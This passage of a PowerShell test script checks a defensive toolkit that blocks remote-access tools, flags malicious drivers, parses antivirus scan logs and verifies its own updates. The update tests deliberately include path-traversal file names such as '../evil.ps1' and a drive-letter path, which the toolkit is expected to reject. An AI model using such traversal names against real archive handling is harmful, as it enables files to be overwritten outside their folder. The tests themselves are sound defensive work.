Assert-Equal "$($c41.Count) $($c41[0].Kind) $($c41[0].Id -eq (Get-FixId 'Block' 'anydesk')) $(@($c41[0].Data.Rules | Where-Object { $_.Name -eq 'explorer.exe' }).Count) $(@($c41[0].Data.Rules | Where-Object { $_.Name -eq 'AnyDesk.exe' }).Count)" '1 Block True 0 1' 'block: the fix has its own rules, checked again'
Assert-Equal ((@(Get-BlockCandidates -Results @($old41) -Config $cfg41 -State (& $state 'anydesk' $true $true) -Support '' -Boot $boot) | ForEach-Object { $_.Kind }) -join ',') 'Unblock' 'block: once blocked, only lifting is left'
$pol = Join-Path ([IO.Path]::GetTempPath()) "rmmtk-pol-$PID"; $act = [IO.Path]::Combine($pol, 'CiPolicies', 'Active'); [void][IO.Directory]::CreateDirectory($act)
[IO.File]::WriteAllBytes("$act/{11111111-2222-3333-4444-555555555555}.cip", (New-BlockPolicy -Rules @((& $rule 'File' 'MsMpEng.exe'))))
$one41 = New-BlockPolicy -Rules @((& $rule 'File' 'game.exe')); [IO.File]::WriteAllBytes("$pol/SiPolicy.p7b", $one41)
Assert-Equal "$(@(Get-PolicyFindings -Managed $false -Folder $pol).Count) $(Test-OwnPolicy "$pol/SiPolicy.p7b") $(Test-OwnPolicy "$pol/nothing.p7b")" '1 True False' 'program rules: a copy of the toolkit''s own under Windows'' name is not somebody else''s'
$one41[4] = $one41[4] -bxor 1; [IO.File]::WriteAllBytes("$pol/SiPolicy.p7b", $one41)
Assert-Equal ((@(Get-PolicyFindings -Managed $false -Folder $pol) | ForEach-Object { "$($_.Severity) $($_.Fix.On)" }) -join ', ') 'High True, Medium False' 'program rules: one that stops virus protection, one that does not'
Assert-Equal ((@(Get-PolicyFindings -Managed $true -Folder $pol) | ForEach-Object { "$($_.Severity) $([bool]$_.Fix)" }) -join ', ') 'Info False, Info False' 'program rules: a company''s own'
Remove-Item -LiteralPath $pol -Recurse -Force
$job41 = @([pscustomobject]@{ Tool = 'Triage'; Computer = 'PC'; Time = '2026-12-01T10:00:00'; Verdict = 'Red'; Instances = @(); Tools = @([pscustomobject]@{ Key = 'anydesk'; Name = 'AnyDesk'; Severity = 'High'; Trusted = $false }); Findings = @(); Sessions = @(); Blockable = $old41.Blockable }
    [pscustomobject]@{ Tool = 'Cleanup'; Time = '2026-12-01T10:10:00'; DryRun = $false; Verdict = 'Green'; Targets = @('anydesk') }, [pscustomobject]@{ Tool = 'Cleanup'; Time = '2026-12-01T10:11:00'; DryRun = $false; Verdict = 'Green'; Targets = @((Get-FixId 'Block' 'anydesk')) })
Assert-Equal "$((Get-JobSummary -Results $job41).Blocked) $((New-JobReport -Results $job41) -match 'Blocked from being installed again</h2><ul class=''yes''>\s*<li><span>AnyDesk<')" 'AnyDesk True' 'block: in the report'
$scan41 = { param($title, $id) [pscustomobject]@{ Tool = 'Triage'; Computer = 'PC'; Time = '2026-12-01T10:30:00'; Verdict = 'Green'; Instances = @(); Tools = @(); Sessions = @(); Blockable = $old41.Blockable; Findings = @([pscustomobject]@{ Severity = 'Info'; Category = 'Keep out'; Title = $title; Fix = [pscustomobject]@{ Id = $id } }) } }
$yes41 = $job41 + (& $scan41 'AnyDesk is blocked' (Get-FixId 'Unblock' 'anydesk')); $no41 = $job41 + (& $scan41 'AnyDesk is gone, but can simply be installed again' (Get-FixId 'Block' 'anydesk'))
Assert-Equal "$((Get-JobSummary -Results $yes41).Blocked)|$((Get-JobSummary -Results $no41).Blocked)|$((New-JobReport -Results $no41) -match 'Still open</h2><ul class=''no''>\s*<li><span>AnyDesk is not blocked<')" 'AnyDesk||True' 'block: the report only claims one that holds'
Assert-Equal "$((Get-JobSummary -Results ($job41 + [pscustomobject]@{ Tool = 'Verify'; Time = '2026-12-01T10:20:00'; DryRun = $false; Verdict = 'Red'; Targets = @((Get-FixId 'Block' 'anydesk')); Findings = @() })).Blocked)" '' 'block: the check says no, so not told'
Assert-Equal "$((Get-JobSummary -Results ($job41 + [pscustomobject]@{ Tool = 'Undo'; Time = '2026-12-01T10:20:00'; DryRun = $false; Verdict = 'Green'; Targets = @((Get-FixId 'Block' 'anydesk')) })).Blocked)" '' 'block: undone, so not told'

# ---------------------------------------------------------------------------
# 42. Drivers that attackers bring along
# ---------------------------------------------------------------------------
Import-Module (Join-Path $root 'lib\RMMToolkit.Drivers.psm1') -Force -DisableNameChecking
$list42 = Get-BadDriverList
$rows42 = @($list42.Values | Select-Object -Unique)
Assert-Equal "$($list42.Count -gt 1800) $(@($list42.Keys | Where-Object { $_ -notmatch '^[0-9a-f]{64}$' }).Count) $(@($rows42 | Where-Object { $_.Kind -notin 'm', 'v' -or -not $_.Name -or $_.Id -notmatch '^[0-9a-f-]{36}$' }).Count)" 'True 0 0' 'drivers: the list is complete and readable'
Assert-Equal @($rows42 | Where-Object { $_.Kind -eq 'v' -and $_.Company -eq 'Microsoft Corporation' }).Count 0 'drivers: none of Windows itself'
# A small program file; its fingerprints were worked out by other means
$b42 = New-Object byte[] 1203; $b42[0] = 0x4D; $b42[1] = 0x5A; $b42[0x3C] = 0x80; $b42[0x80] = 0x50; $b42[0x81] = 0x45; $b42[0x98] = 0x0B; $b42[0x99] = 2
for ($i = 600; $i -lt 1203; $i++) { $b42[$i] = ($i * 7) % 251 }
[BitConverter]::GetBytes(0x12345678).CopyTo($b42, 0x80 + 88)
$dir42 = Join-Path ([IO.Path]::GetTempPath()) "rmmtk-drv-$PID"; [void][IO.Directory]::CreateDirectory($dir42); $f42 = Join-Path $dir42 'a.sys'; [IO.File]::WriteAllBytes($f42, $b42)
Assert-Equal (@(Get-DriverPrints $f42) -join ' ') '754535067ceaedd97a0725b184e03cc3549dac1ed7983b00b3fc8d2a990eff9c 1a8f674a5388ce10e0d1d0a9abcacebf72896c18629787558695eb1a52a83fd0' 'drivers: fingerprints of a file without signature'
# The same with a signature at the end and another checksum: still the same driver
$s42 = New-Object byte[] 1224; $b42.CopyTo($s42, 0); [BitConverter]::GetBytes(1208).CopyTo($s42, 0x80 + 168); [BitConverter]::GetBytes(16).CopyTo($s42, 0x80 + 172); $s42[1208] = 16; $s42[0x80 + 88] = 1
[IO.File]::WriteAllBytes($f42, $s42)
Assert-Equal @(Get-DriverPrints $f42)[1] '1a8f674a5388ce10e0d1d0a9abcacebf72896c18629787558695eb1a52a83fd0' 'drivers: a signature changes nothing'
[IO.File]::WriteAllText($f42, ('MZ' + ('x' * 600))); Assert-Equal @(Get-DriverPrints $f42).Count 1 'drivers: a broken file causes no error'
[IO.File]::WriteAllText($f42, 'no program'); Assert-Equal "$(Get-DriverPrints $f42)$(Find-BadDriver $f42)$(Find-BadDriver "$f42.none")" '' 'drivers: other files are nothing'
$list42['1a8f674a5388ce10e0d1d0a9abcacebf72896c18629787558695eb1a52a83fd0'] = [pscustomobject]@{ Kind = 'm'; Name = 'evil.sys'; Company = ''; Id = '0' }; [IO.File]::WriteAllBytes($f42, $s42)
Assert-Equal (Find-BadDriver $f42).Name 'evil.sys' 'drivers: found by content, whatever it is called'
$l42 = @(Get-LooseDriverFindings @($f42)); Assert-Equal "$($l42.Count) $($l42[0].Severity) $($l42[0].Title)" '1 High Malicious driver, only the file: evil.sys' 'drivers: a loose file'
$list42['1a8f674a5388ce10e0d1d0a9abcacebf72896c18629787558695eb1a52a83fd0'].Kind = 'v'; Assert-Equal "$(@(Get-LooseDriverFindings @($f42)).Count) $(@(Get-LooseDriverFindings @($f42) @([pscustomobject]@{ Detail = "An honest driver. 'x', loaded now, $f42. More: y" })).Count)" '1 0' 'drivers: a weak one is not told twice'
$list42['1a8f674a5388ce10e0d1d0a9abcacebf72896c18629787558695eb1a52a83fd0'].Kind = 'm'; $same42 = { param($fix) @(Get-LooseDriverFindings @($f42) @([pscustomobject]@{ Detail = "Bad. 'x', loaded now, $f42. More: y"; Fix = $fix })).Count }
Assert-Equal "$(& $same42 'yes') $(& $same42 $null)" '1 0' 'drivers: the file stays when Windows needs the driver to start'
$list42.Remove('1a8f674a5388ce10e0d1d0a9abcacebf72896c18629787558695eb1a52a83fd0'); Remove-Item -LiteralPath $dir42 -Recurse -Force
$oldRoot = $env:SystemRoot; $oldDrive = $env:SystemDrive; $env:SystemRoot = 'C:\Windows'; $env:SystemDrive = 'C:'
Assert-Equal ((@('\SystemRoot\System32\drivers\a.sys', 'System32\drivers\a.sys', '\??\C:\Temp\a.sys', '', '"C:\x y\a.sys"', '\Windows\a.sys') | ForEach-Object { Resolve-DriverPath $_ 'svc' }) -join '|') `
    'C:\Windows\System32\drivers\a.sys|C:\Windows\System32\drivers\a.sys|C:\Temp\a.sys|C:\Windows\System32\drivers\svc.sys|C:\x y\a.sys|C:\Windows\a.sys' 'drivers: every way of writing the path'
$env:SystemRoot = $oldRoot; $env:SystemDrive = $oldDrive
Assert-Equal ((@(@('m', 'C:\Windows\System32\drivers\a.sys', $false), @('v', 'C:\Windows\System32\drivers\a.sys', $false), @('v', 'C:\Program Files\MSI Afterburner\RTCore64.sys', $false), @('v', 'C:\Windows\Temp\cpuz.sys', $false), @('v', 'C:\Program Files\x\a.sys', $true)) |
    ForEach-Object { Get-DriverRating $_[0] $_[1] $_[2] }) -join ',') 'High,Low,Low,Medium,Medium' 'drivers: rated by kind and place'
$d42 = { param($start, $name = 'x') [pscustomobject]@{ Name = $name; Path = 'C:\x.sys'; Start = $start } }
Assert-Equal ((@((New-DriverFix (& $d42 3) @{} -On), (New-DriverFix (& $d42 0) @{}), (New-DriverFix (& $d42 4) @{}), (New-DriverFix (& $d42 3 'kbd') @{ kbd = $true })) | ForEach-Object { "$(if ($_) { "$($_.Kind) $($_.On) $($_.Data.Changes[0].To)" } else { '-' })" }) -join ',') 'Registry True 4,-,-,-' 'drivers: never one that disks or the keyboard need'
$read42 = { param($hive, $path) if ($path -like '*CI\Config') { @{ VulnerableDriverBlocklistEnable = 0 } } }
Assert-Equal ((@(Get-ProtectionFindings -Read $read42 -Managed $false) | ForEach-Object { "$($_.Severity) $($_.Fix.Data.Changes[0].To) $($_.Title)" }) -join '|') 'Medium 1 Windows no longer refuses dangerous drivers (its blocklist is off)' 'drivers: Windows'' own list is off'

# ---------------------------------------------------------------------------
# 43. Second opinion
# ---------------------------------------------------------------------------
Import-Module (Join-Path $root 'lib\RMMToolkit.Scanner.psm1') -Force -DisableNameChecking
# Real output of msert.exe /Q /N, with an older run before it
$log43 = @'
Microsoft Safety Scanner v1.467, (build 1.467.178.0)
Started On Thu Dec 24 10:00:00 2026
Threat Detected: Virus:DOS/EICAR_Test_File, not removed.
  Action: NoAction, Result: 0x00000000
    file://C:\old\eicar.com
Return code: 7 (0x7)
---------------------------------------------------------------------------------------
Microsoft Safety Scanner v1.467, (build 1.467.178.0)
Started On Sat Dec 26 05:54:07 2026
Engine: 1.1.26110.10
Run Mode: Scan Run in Quiet Mode
Quick Scan Results:
-------------------
Threat Detected: Trojan:Win32/Gracing.I, not removed.
  Action: NoAction, Result: 0x00000000
    process://pid:2644,ProcessStart:134427380209593943
    file://C:\Users\Pat\AppData\Local\Temp\setup.exe
        SigSeq: 0x00038CBDF7AA848B
Results Summary:
----------------
Found Trojan:Win32/Gracing.I, not removed.
Microsoft Safety Scanner Finished On Sat Dec 26 05:59:49 2026
Return code: 7 (0x7)
'@
$m43 = ConvertFrom-SafetyScannerLog $log43
Assert-Equal "$($m43.Finished) $($m43.Code) $($m43.Found.Count) $($m43.Found[0].Name) $($m43.Found[0].Items -join ',') $($m43.Found[0].Running)" 'True 7 1 Trojan:Win32/Gracing.I C:\Users\Pat\AppData\Local\Temp\setup.exe True' 'second opinion: Safety Scanner, what and where, only the last run'
$m43 = ConvertFrom-SafetyScannerLog "Started On Sat Dec 26 05:54:07 2026`nNo infection found.`nReturn code: 0 (0x0)"
Assert-Equal "$($m43.Finished) $($m43.Code) $($m43.Found.Count)" 'True 0 0' 'second opinion: Safety Scanner, nothing found'
# Real find on a PC with another virus protection in charge
$off43 = (ConvertFrom-SafetyScannerLog "Started On Wed Dec 30 22:30:16 2026`nThreat Detected: VirTool:Win32/DefenderTamperingRestore, not removed.`n  Action: NoAction, Result: 0x00000000`n    regkeyvalue://hklm\software\microsoft\windows defender\\DisableAntiSpyware`n        SigSeq: 0x0000055555C57273`nReturn code: 7 (0x7)").Found[0]
$av43 = { param($on) [pscustomobject]@{ Others = @([pscustomobject]@{ Name = 'Sample Antivirus'; On = $on }) } }
$more43 = [pscustomobject]@{ Name = $off43.Name; Items = @($off43.Items) + 'C:\x\off.exe' }
Assert-Equal "$(Test-DefenderSwitch $off43 (& $av43 $true)) $(Test-DefenderSwitch $off43 (& $av43 $false)) $(Test-DefenderSwitch $off43 ([pscustomobject]@{ Others = @() })) $(Test-DefenderSwitch $more43 (& $av43 $true)) $(Test-DefenderSwitch ([pscustomobject]@{ Name = 'Trojan:Win32/Gracing.I'; Items = @($off43.Items) }) (& $av43 $true))" 'True False False False False' 'second opinion: Defender switched off is normal only while another protection is on, and only that setting'
$def43 = { param($mode, $on = $true) [pscustomobject]@{ Available = $true; AMServiceEnabled = $on; AMRunningMode = $mode } }; $good43 = [pscustomobject]@{ Path = 'E:\msert.exe'; Good = $true; Made = (Get-Date).AddDays(-2) }; $fake43 = [pscustomobject]@{ Path = 'E:\msert.exe'; Good = $false; Made = (Get-Date) }; $old43 = [pscustomobject]@{ Path = 'E:\msert.exe'; Good = $true; Made = (Get-Date).AddDays(-11) }
Assert-Equal ((@((Get-ScannerChoice (& $def43 'Normal') $good43), (Get-ScannerChoice (& $def43 'Passive Mode') $null), (Get-ScannerChoice (& $def43 'Not running' $false) $good43), (Get-ScannerChoice $null $good43), (Get-ScannerChoice (& $def43 'Normal') $good43 'SafetyScanner')) |
    ForEach-Object { $_.Name }) -join ',') 'Defender,Defender,SafetyScanner,SafetyScanner,SafetyScanner' 'second opinion: which scanner'
Assert-Equal ((@((Get-ScannerChoice $null $null), (Get-ScannerChoice $null $fake43), (Get-ScannerChoice (& $def43 'Normal') $null 'SafetyScanner'), (Get-ScannerChoice (& $def43 'Normal') $fake43 'SafetyScanner')) | ForEach-Object { "$($_.Name)|$($_.Why -match 'not signed by Microsoft')" }) -join ',') '|False,|True,|False,|True' 'second opinion: a msert.exe of somebody else is never started'
$other43 = [pscustomobject]@{ Available = $false; AMRunningMode = ''; Others = @([pscustomobject]@{ Name = 'Sample Antivirus'; On = $true }) }
Assert-Equal ((Get-ScannerChoice $other43 $null).Why -match '^Sample Antivirus is in charge .* Put this PC online: the toolkit then downloads') $true 'second opinion: names the virus protection in charge'
$both43 = [pscustomobject]@{ Available = $true; AMServiceEnabled = $true; AMRunningMode = 'Passive Mode'; Others = @([pscustomobject]@{ Name = 'Sample Antivirus'; On = $true }) }
Assert-Equal ((@((Get-ScannerChoice $both43 $good43), (Get-ScannerChoice $both43 $null 'Auto' $true), (Get-ScannerChoice $both43 $old43 'Auto' $true), (Get-ScannerChoice $both43 $fake43 'Auto' $true), (Get-ScannerChoice $both43 $null), (Get-ScannerChoice $other43 $old43), (Get-ScannerChoice (& $def43 'Normal') $null 'Auto' $true)) | ForEach-Object { "$($_.Name) $($_.Fetch)" }) -join ',') `
    'SafetyScanner False,SafetyScanner True,SafetyScanner True,SafetyScanner True,Defender False, False,Defender False' 'second opinion: with another virus protection the Safety Scanner, fetched when there is none that works'
Assert-Equal ((Get-FoundFiles @('C:\a\x.exe', 'C:\a\mail.zip->inside.exe', 'C:\a\box.pst->mail->x.exe', 'pid:12,ProcessStart:1', 'HKLM\SOFTWARE\x', 'C:\gone.exe', 'C:\a\x.exe') { param($p) $p -notlike '*gone*' }) -join ',') 'C:\a\x.exe,C:\a\mail.zip' 'second opinion: which files can be moved away, never a whole mailbox'
Assert-Equal ((@('C:\Program Files\App\a.exe', 'C:\Windows\a.exe', 'C:\Program Files (x86)\App\sub\b.dll') | ForEach-Object { [bool](Test-FixFile $_ { $true } -Programs) }) -join ',') 'False,True,False' 'virus find: a file of a program may go, one of Windows never'
Assert-Equal ([bool](Test-FixFile 'C:\Program Files\App' { $false } -Programs)) $true 'virus find: never the folder of a program'
Assert-Equal ((New-Fix -Kind File -Target 'C:\x\a.exe' -Value 'virus AA' -Text t).Id -ne (New-Fix -Kind File -Target 'C:\x\a.exe' -Value 'virus BB' -Text t).Id) $true 'virus find: another content is another item'
$t43 = @(ConvertFrom-DefenderText "Scan starting...`r`nScan finished.`r`nScanning C:\x found 1 threats.`r`n`r`n<===LIST OF DETECTED THREATS===>`r`n----- Threat information -----`r`nThreat                  : Virus:DOS/EICAR_Test_File`r`nResources               : 2 total`r`n    file                : C:\x\a b.com`r`n    containerfile       : C:\x\c.zip`r`n-----`r`n")
Assert-Equal "$($t43.Count) $($t43[0].Name) $($t43[0].Items -join '|')" '1 Virus:DOS/EICAR_Test_File C:\x\a b.com|C:\x\c.zip' 'second opinion: reads Defender''s list'
Assert-Equal @(ConvertFrom-DefenderText "Scan starting...`r`nScan finished.`r`nScanning C:\x found no threats.").Count 0 'second opinion: nothing found'
$ok43 = @([pscustomobject]@{ Tool = 'Triage'; Time = '2026-12-01T10:00:00'; Verdict = 'Green'; Targets = @() }, [pscustomobject]@{ Tool = 'Scanner'; Time = '2026-12-01T11:00:00'; Verdict = 'Green'; ExitCode = 0; Targets = @('Microsoft Defender'); NextStep = 'Microsoft Defender found nothing (quick scan, 4 minutes).' })
$s43 = Get-ScannerSummary -Results $ok43 -Now ([datetime]'2026-12-02'); Assert-Equal "$($s43.Name) $($s43.Finished) $($s43.Verdict)" 'Microsoft Defender True Green' 'second opinion: the latest one'
Assert-Equal @(Get-ScannerSummary -Results $ok43 -Now ([datetime]'2026-12-20') | Where-Object { $_ }).Count 0 'second opinion: an old one no longer counts'
$job43 = @($job41 + [pscustomobject]@{ Tool = 'Scanner'; Time = '2026-12-01T11:00:00'; Verdict = 'Green'; ExitCode = 0; DryRun = $false; Targets = @('Microsoft Defender'); NextStep = 'Microsoft Defender found nothing (quick scan, 4 minutes).' })
Assert-Equal "$((New-JobReport -Results $job43) -match 'Virus scan</h2><ul class=''dash''>\s*<li><span>Microsoft Defender found nothing')" 'True' 'second opinion: in the report'
Assert-Equal (Get-ToolkitGuide -Results $job43).Title (Get-ToolkitGuide -Results $job41).Title 'second opinion: does not change what comes next'
# Something found: with a tick in the next scan, and the sheet says when it is dealt with
$fix43 = New-Fix -Kind File -Target 'C:\Users\Pat\a.exe' -Value 'virus AA' -Text 'Stop it and move it to the evidence folder'
$see43 = [pscustomobject]@{ Tool = 'Triage'; Time = '2026-12-01T11:30:00'; Verdict = 'Amber'; Findings = @([pscustomobject]@{ Severity = 'Medium'; Category = 'Virus scan'; Title = 'Trojan:Win32/Sample.A in C:\Users\Pat\a.exe'; Fix = $fix43 }); Tools = @(); Instances = @(); Sessions = @(); Connections = @() }
$hit43 = [pscustomobject]@{ Tool = 'Scanner'; Time = '2026-12-01T11:00:00'; Verdict = 'Red'; ExitCode = 2; Targets = @('Microsoft Safety Scanner', $fix43.Id); NextStep = 'Microsoft Safety Scanner found 1 thing that needs your attention.' }
$gone43 = [pscustomobject]@{ Tool = 'Cleanup'; Time = '2026-12-01T12:00:00'; Verdict = 'Green'; ExitCode = 0; DryRun = $false; Targets = @($fix43.Id); Findings = @() }
Assert-Equal (Get-JobSummary -Results @($hit43, $see43)).Scanner.Text $hit43.NextStep 'virus find: open until somebody deals with it'
$j43 = Get-JobSummary -Results @($hit43, $see43, $gone43); Assert-Equal "$($j43.Scanner.Text) $(Format-FixedList $j43.Fixed)" 'Microsoft Safety Scanner found 1 file, removed. Malware removed: a.exe (Trojan:Win32/Sample.A)' 'virus find: removed, on the sheet'
Assert-Equal (Get-JobSummary -Results @($hit43, $see43) -Marks @{ 'Virus scan|Trojan:Win32/Sample.A in C:\Users\Pat\a.exe' = 'wrong' }).Scanner.Text 'Microsoft Safety Scanner found nothing harmful.' 'virus find: a false alarm is not on the customer''s sheet'
$one43 = Join-Path ([IO.Path]::GetTempPath()) "rmmtk43-$PID"; [void][IO.Directory]::CreateDirectory($one43); Save-OneClickJob -OutputRoot $one43 -Job (New-OneClickJob -Keys 'anydesk' -VirusScan $true)
Assert-Equal (Get-OneClickJob -OutputRoot $one43).VirusScan $true 'one-click: the virus scan at the end is remembered across a restart'
Remove-Item $one43 -Recurse -Force

# ---------------------------------------------------------------------------
# Version 2.5: the toolkit updates itself
# ---------------------------------------------------------------------------
Import-Module (Join-Path $root 'lib\RMMToolkit.Update.psm1') -Force -DisableNameChecking
Add-Type -AssemblyName System.IO.Compression
$dir44 = Join-Path ([IO.Path]::GetTempPath()) "rmmtk-update-$([guid]::NewGuid().ToString('N'))"
$utf44 = New-Object Text.UTF8Encoding $false
function New-Version44([string]$Version, [Collections.IDictionary]$Files) {      # path -> content, with a list that fits
    $all = [ordered]@{}; foreach ($k in $Files.Keys) { $all[$k] = $utf44.GetBytes($Files[$k]) }
    $all['checksums.txt'] = $utf44.GetBytes("# RMM Toolkit $Version, 2026-12-01`n$(@($Files.Keys | ForEach-Object { "$(Get-Sha256 $all[$_])  $_" }) -join "`n")`n"); $all
}
function New-Zip44([Collections.IDictionary]$Files, [string]$Top = 'RMM-Toolkit/') {
    $m = New-Object IO.MemoryStream; $z = New-Object IO.Compression.ZipArchive($m, [IO.Compression.ZipArchiveMode]::Create, $true)
    foreach ($k in $Files.Keys) { $s = $z.CreateEntry("$Top$k").Open(); $s.Write($Files[$k], 0, $Files[$k].Length); $s.Dispose() }
    $z.Dispose(); return ,$m.ToArray()
}
function Write-Folder44([string]$To, [Collections.IDictionary]$Files) { foreach ($k in $Files.Keys) { $f = Join-Path $To $k; [void][IO.Directory]::CreateDirectory((Split-Path -Parent $f)); [IO.File]::WriteAllBytes($f, $Files[$k]) } }
function Read-Folder44([string]$From) { @([IO.Directory]::GetFiles($From, '*', 'AllDirectories') | ForEach-Object { "$($_.Substring($From.Length + 1).Replace('\', '/'))=$([IO.File]::ReadAllText($_))" } | Where-Object { $_ -notlike 'checksums.txt=*' } | Sort-Object) -join '; ' }
$try44 = { param($Action) try { & $Action | Out-Null; 'worked' } catch { $_.Exception.Message } }
$old44 = New-Version44 '2.5.0' ([ordered]@{ 'Launch.bat' = 'old'; 'lib/A.psm1' = 'old a'; 'lib/Gone.psm1' = 'gone'; 'lib/GoneMine.psm1' = 'gone'; 'config/company.json' = 'c1'; 'config/rmm-signatures.json' = 's1'; 'config/ioc-watchlist.json' = 'w1' })
$new44 = New-Version44 '2.6.0' ([ordered]@{ 'Launch.bat' = 'new'; 'lib/A.psm1' = 'new a'; 'lib/B.psm1' = 'new b'; 'config/company.json' = 'c2'; 'config/rmm-signatures.json' = 's2'; 'config/ioc-watchlist.json' = 'w2' })
$zip44 = New-Zip44 $new44; $sha44 = Get-Sha256 $zip44
$fresh44 = {
    if (Test-Path $dir44) { Remove-Item $dir44 -Recurse -Force }; Write-Folder44 $dir44 $old44
    [IO.File]::WriteAllText((Join-Path $dir44 'config/my-settings.json'), 'mine'); [IO.File]::WriteAllText((Join-Path $dir44 'msert.exe'), 'scanner'); [IO.File]::WriteAllText((Join-Path $dir44 'lib/GoneMine.psm1'), 'my change')
}
& $fresh44; $was44 = Read-Folder44 $dir44
Assert-Equal "$((Get-FileList $dir44).Version) $((Get-FileList $dir44).Built.ToString('yyyy-MM-dd')) $((Get-FileList $dir44).Files.Count)" '2.5.0 2026-12-01 7' 'update: reads the list of files'
Assert-Equal @(Get-FileList $root | Where-Object { $_ }).Count 0 'update: a copy of the source has no list'
Assert-Equal "$(@(Test-ToolkitFiles $dir44 | ForEach-Object { "$($_.Path) $($_.State) $($_.Yours)" }))" 'lib/GoneMine.psm1 changed False' 'update: notices a changed file'
[IO.File]::WriteAllText((Join-Path $dir44 'config/rmm-signatures.json'), 'my tools'); Remove-Item (Join-Path $dir44 'lib/A.psm1')
Assert-Equal (@(Test-ToolkitFiles $dir44 | ForEach-Object { "$($_.Path) $($_.State) $($_.Yours)" }) -join ', ') 'config/rmm-signatures.json changed True, lib/A.psm1 missing False, lib/GoneMine.psm1 changed False' 'update: tells your changes from damage'

# Nothing changes when anything is wrong with the download
& $fresh44
$bad44 = { param($Files) $z = New-Zip44 $Files; & $try44 { Install-ToolkitUpdate -Root $dir44 -Zip $z -Sha256 (Get-Sha256 $z) -Version '2.6.0' } }
Assert-Equal (& $try44 { Install-ToolkitUpdate -Root $dir44 -Zip $zip44 -Sha256 ('0' * 64) -Version '2.6.0' }) 'The download is damaged: its checksum is wrong. Try again.' 'update: wrong checksum'
Assert-Equal (& $try44 { Install-ToolkitUpdate -Root $dir44 -Zip $zip44 -Sha256 $sha44 -Version '2.5.0' }) 'Version 2.5.0 is not newer than this one (2.5.0).' 'update: never goes back'
Assert-Equal (& $try44 { Install-ToolkitUpdate -Root $dir44 -Zip $zip44 -Sha256 $sha44 -Version '2.7.0' }) 'The download says it is version 2.6.0, not 2.7.0.' 'update: another version than announced'
$x44 = [ordered]@{}; foreach ($k in $new44.Keys) { $x44[$k] = $new44[$k] }; $x44['lib/A.psm1'] = $utf44.GetBytes('other')
Assert-Equal (& $bad44 $x44) 'The download is damaged: lib/A.psm1' 'update: a file that does not fit the list'
$x44 = [ordered]@{}; foreach ($k in $new44.Keys) { $x44[$k] = $new44[$k] }; $x44['lib/More.psm1'] = $utf44.GetBytes('x')
Assert-Equal (& $bad44 $x44) "The download has a file that doesn't belong there: lib/More.psm1" 'update: a file that is not in the list'
Assert-Equal ((& $bad44 (New-Version44 '2.6.0' ([ordered]@{ '../evil.ps1' = 'x' }))) -match "a line that doesn't belong there: [0-9a-f]+  \.\./evil") 'True' 'update: a file outside the folder'
Assert-Equal ((& $bad44 (New-Version44 '2.6.0' ([ordered]@{ 'lib/C:/evil.ps1' = 'x' }))) -match "doesn't belong there") 'True' 'update: a file on another drive'
$x44 = [ordered]@{}; foreach ($k in $new44.Keys) { if ($k -ne 'checksums.txt') { $x44[$k] = $new44[$k] } }
Assert-Equal ((& $bad44 $x44) -match "Version 2.6.0 can't be installed this way") 'True' 'update: a download without a list'
$x44 = $zip44[0..([int]($zip44.Length / 2))]; Assert-Equal ((& $try44 { Install-ToolkitUpdate -Root $dir44 -Zip $x44 -Sha256 (Get-Sha256 $x44) -Version '2.6.0' }) -ne 'worked') 'True' 'update: half a zip'
Assert-Equal (Read-Folder44 $dir44) $was44 'update: nothing changed by any of these'

# A good one
[IO.File]::WriteAllText((Join-Path $dir44 'config/rmm-signatures.json'), 'my tools'); [IO.File]::WriteAllText((Join-Path $dir44 'config/company.json'), 'my company'); [IO.File]::SetAttributes((Join-Path $dir44 'lib/A.psm1'), 'ReadOnly')
$said44 = @(Install-ToolkitUpdate -Root $dir44 -Zip $zip44 -Sha256 $sha44 -Version '2.6.0')
$good44 = 'config/company.json=my company; config/ioc-watchlist.json=w2; config/my-settings.json=mine; config/rmm-signatures.before-2.6.0.json=my tools; config/rmm-signatures.json=s2; Launch.bat=new; lib/A.psm1=new a; lib/B.psm1=new b; lib/GoneMine.psm1=my change; msert.exe=scanner'
Assert-Equal ((Read-Folder44 $dir44) -replace '\s') ($good44 -replace '\s') 'update: new files in, old ones out, yours kept'
Assert-Equal "$($said44.Count) $((Get-FileList $dir44).Version) $(@(Test-ToolkitFiles $dir44 | ForEach-Object { "$($_.Path) $($_.Yours)" }))" '2 2.6.0 config/company.json True' 'update: says what it kept'

# Cut off at every possible place: the next start finishes it
foreach ($n in 0..($new44.Count - 1)) {
    & $fresh44; $r44 = Join-Path $dir44 'rmmtk-update'; Write-Folder44 $r44 $new44; [void](New-Item -ItemType Directory (Join-Path $dir44 'rmmtk-update.part'))
    $i = 0; foreach ($k in $new44.Keys) { if ($i -lt $n) { Remove-Item (Join-Path $r44 $k); [IO.File]::WriteAllBytes((Join-Path $dir44 $k), $new44[$k]) }; $i++ }
    $open44 = Test-UnfinishedUpdate $dir44; Complete-ToolkitUpdate -Root $dir44
    $left44 = @(Test-ToolkitFiles $dir44).Count; Assert-Equal "$open44 $left44 $(Test-UnfinishedUpdate $dir44) $([IO.File]::ReadAllText((Join-Path $dir44 'config/my-settings.json')))" 'True 0 False mine' "update: cut off after $n files, then finished"
}
[IO.File]::WriteAllText((Join-Path $dir44 'CHANGELOG.md'), "# Changes`n`n## 2.7.0`n`n- **Two.** More`n  - x`n- Plain line. Rest`n`n## 2.6.0`n`n- **One:** more`n`n## 2.5.0`n`n- **Old.** x`n")
Assert-Equal (@(Get-WhatsNew $dir44 '2.5.0') -join '|') 'Two|Plain line|One:' 'update: headlines of what is new'
Remove-Item $dir44 -Recurse -Force
Assert-Equal (& $try44 { Open-Address 'http://192.0.2.1/x' }) '192.0.2.1 is asked without encryption: anybody in between could change the answer.' 'update: nothing without encryption'

# The weekly lists: what is new becomes the next version; a source that suddenly shrinks is refused
$dir45 = Join-Path ([IO.Path]::GetTempPath()) "rmmtk-lists-$([guid]::NewGuid().ToString('N'))"
foreach ($x in 'lib', 'config', 'tools') { [void](New-Item -ItemType Directory (Join-Path $dir45 $x) -Force); Copy-Item (Join-Path $root "$x/*") (Join-Path $dir45 $x) }
[IO.File]::WriteAllText("$dir45/CHANGELOG.md", "# Changes`n`n## $(Get-ToolkitVersion)`n`n- x`n")
$json45 = { param($n, $extra) '[' + (@(1..$n | ForEach-Object { "{`"Id`":`"id-$_`",`"Category`":`"vulnerable driver`",`"Tags`":[`"d$_.sys`"],`"KnownVulnerableSamples`":[{`"SHA256`":`"$(('{0:x4}' -f $_) * 16)`",`"Company`":`"Maker`",`"Sections`":{`"init`":1,`"INIT`":2}}]}" }) + @($extra | Where-Object { $_ }) -join ',') + ']' }
